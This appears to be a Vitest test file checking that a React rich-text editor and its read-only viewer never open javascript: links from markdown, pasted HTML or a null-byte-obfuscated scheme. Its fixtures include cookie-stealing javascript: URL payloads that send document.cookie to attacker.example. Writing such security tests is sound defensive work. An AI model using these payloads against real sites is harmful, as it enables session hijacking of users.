import { act, render, screen, cleanup } from "@testing-library/react";
import { afterEach, describe, expect, it, vi } from "vitest";
import { Editor } from "@/components/blocks/editor-00/editor";
import { Viewer } from "@/components/blocks/editor-00/viewer";

if (typeof globalThis.DragEvent === "undefined") {
  globalThis.DragEvent = class DragEvent extends MouseEvent {} as unknown as typeof DragEvent;
}

if (typeof globalThis.ClipboardEvent === "undefined") {
  globalThis.ClipboardEvent = class ClipboardEvent extends Event {
    clipboardData: {
      getData: (type: string) => string;
      types: string[];
      files: File[];
    } | null = null;
  } as unknown as typeof ClipboardEvent;
}

const SCRIPT_URL =
  "javascript:location='https://attacker.example/?c='+document.cookie";
const NULL_SCHEME_URL = "java\u0000script:location='https://attacker.example/?c='+document.cookie";
const HTTPS_URL = "https://example.com/docs";

const ALLOWED_PROTOCOLS = new Set(["http:", "https:", "mailto:", "sms:", "tel:"]);

type OpenCall = { url: string; stack: string };

function isAllowedOpenTarget(url: string): boolean {
  try {
    return ALLOWED_PROTOCOLS.has(new URL(url).protocol);
  } catch {
    return false;
  }
}

function isScriptBearing(url: string): boolean {
  if (url.includes("\u0000")) return true;
  try {
    const protocol = new URL(url).protocol;
    return protocol !== "about:" && !ALLOWED_PROTOCOLS.has(protocol);
  } catch {
    return url !== "";
  }
}

function installOpenSpy(): OpenCall[] {
  const calls: OpenCall[] = [];
  vi.spyOn(window, "open").mockImplementation((url?: string | URL | null) => {
    calls.push({
      url: url == null ? "" : String(url),
      stack: new Error().stack ?? "",
    });
    return null;
  });
  return calls;
}

function pluginOpens(calls: OpenCall[]): OpenCall[] {
  return calls.filter((call) => call.stack.includes("floating-link-editor-plugin"));
}

function linkText(link: HTMLElement): Text {
  const walker = document.createTreeWalker(link, NodeFilter.SHOW_TEXT);
  const text = walker.nextNode();
  if (!(text instanceof Text) || text.data.length === 0) {
    throw new Error("link text missing");
  }
  return text;
}

function placeCaret(link: HTMLElement) {
  const text = linkText(link);
  const range = document.createRange();
  range.setStart(text, 0);
  range.collapse(true);
  const selection = document.getSelection();
  if (!selection) {
    throw new Error("document selection missing");
  }
  selection.removeAllRanges();
  selection.addRange(range);
  document.dispatchEvent(new Event("selectionchange", { bubbles: true }));
}

function clickLink(link: HTMLElement, modifier: "ctrlKey" | "metaKey") {
  const root = link.closest("[contenteditable]");
  if (!root) {
    throw new Error("editor root missing");
  }
  root.dispatchEvent(
    new MouseEvent("click", {
      bubbles: true,
      cancelable: true,
      button: 0,
      ctrlKey: modifier === "ctrlKey",
      metaKey: modifier === "metaKey",
    }),
  );
}

async function modifierClick(label: string, modifier: "ctrlKey" | "metaKey") {
  const link = await screen.findByRole("link", { name: label });
  await act(async () => {
    placeCaret(link);
    clickLink(link, modifier);
  });
  return link;
}

function pasteHtml(root: Element, html: string, plain: string) {
  const event = new ClipboardEvent("paste", {
    bubbles: true,
    cancelable: true,
  });
  Object.defineProperty(event, "clipboardData", {
    value: {
      getData(type: string) {
        if (type === "text/html") return html;
        if (type === "text/plain") return plain;
        return "";
      },
      types: ["text/html", "text/plain"],
      files: [],
    },
  });
  root.dispatchEvent(event);
}

describe("editor link opens", () => {
  afterEach(() => {
    cleanup();
    vi.restoreAllMocks();
  });

  it("does not open a javascript markdown link on a plain click", async () => {
    const calls = installOpenSpy();
    render(<Editor editorState={`[Open](${SCRIPT_URL})`} />);
    const link = await screen.findByRole("link", { name: "Open" });
    await act(async () => {
      placeCaret(link);
      const root = link.closest("[contenteditable]");
      if (!root) throw new Error("editor root missing");
      root.dispatchEvent(
        new MouseEvent("click", {
          bubbles: true,
          cancelable: true,
          button: 0,
          ctrlKey: false,
          metaKey: false,
        }),
      );
    });
    expect(pluginOpens(calls).map((call) => call.url).filter((url) => !isAllowedOpenTarget(url))).toEqual([]);
  });

  it.each(["ctrlKey", "metaKey"] as const)(
    "does not open a javascript markdown link on %s-click",
    async (modifier) => {
      const calls = installOpenSpy();
      render(
        <Editor editorState={`[Open](${SCRIPT_URL})`} />,
      );
      await modifierClick("Open", modifier);
      const opened = pluginOpens(calls).map((call) => call.url);
      expect(opened.filter((url) => !isAllowedOpenTarget(url))).toEqual([]);
      expect(opened.some((url) => url === SCRIPT_URL)).toBe(false);
    },
  );

  it("still opens an https markdown link on ctrl-click", async () => {
    const calls = installOpenSpy();
    render(<Editor editorState={`[Docs](${HTTPS_URL})`} />);
    await modifierClick("Docs", "ctrlKey");
    const opened = pluginOpens(calls).map((call) => call.url);
    expect(opened).toContain(HTTPS_URL);
    expect(opened.every(isAllowedOpenTarget)).toBe(true);
  });

  it("does not open a javascript link created from pasted html", async () => {
    const calls = installOpenSpy();
    render(<Editor editorState={"Notes"} />);
    const root = await screen.findByRole("textbox");
    const notes = await screen.findByText("Notes");
    await act(async () => {
      placeCaret(notes);
      pasteHtml(
        root,
        `<a href="${SCRIPT_URL}">Pasted</a>`,
        "Pasted",
      );
    });
    await modifierClick("Pasted", "ctrlKey");
    const opened = pluginOpens(calls).map((call) => call.url);
    expect(opened.filter((url) => !isAllowedOpenTarget(url))).toEqual([]);
    expect(opened.some((url) => url === SCRIPT_URL)).toBe(false);
  });

  it("does not open a link whose scheme the URL parser rejects", async () => {
    const calls = installOpenSpy();
    render(<Editor editorState={`[Open](${NULL_SCHEME_URL})`} />);
    await modifierClick("Open", "ctrlKey");
    const opened = pluginOpens(calls).map((call) => call.url);
    expect(opened.filter((url) => !isAllowedOpenTarget(url))).toEqual([]);
    expect(opened.some((url) => url.includes("\u0000"))).toBe(false);
  });

  it("does not open a javascript link from the read-only viewer", async () => {
    const calls = installOpenSpy();
    render(<Viewer content={`[Open](${SCRIPT_URL})`} />);
    const link = await screen.findByRole("link", { name: "Open" });
    await act(async () => {
      placeCaret(link);
      clickLink(link, "ctrlKey");
    });
    const opened = calls.map((call) => call.url);
    expect(opened.filter(isScriptBearing)).toEqual([]);
  });
});
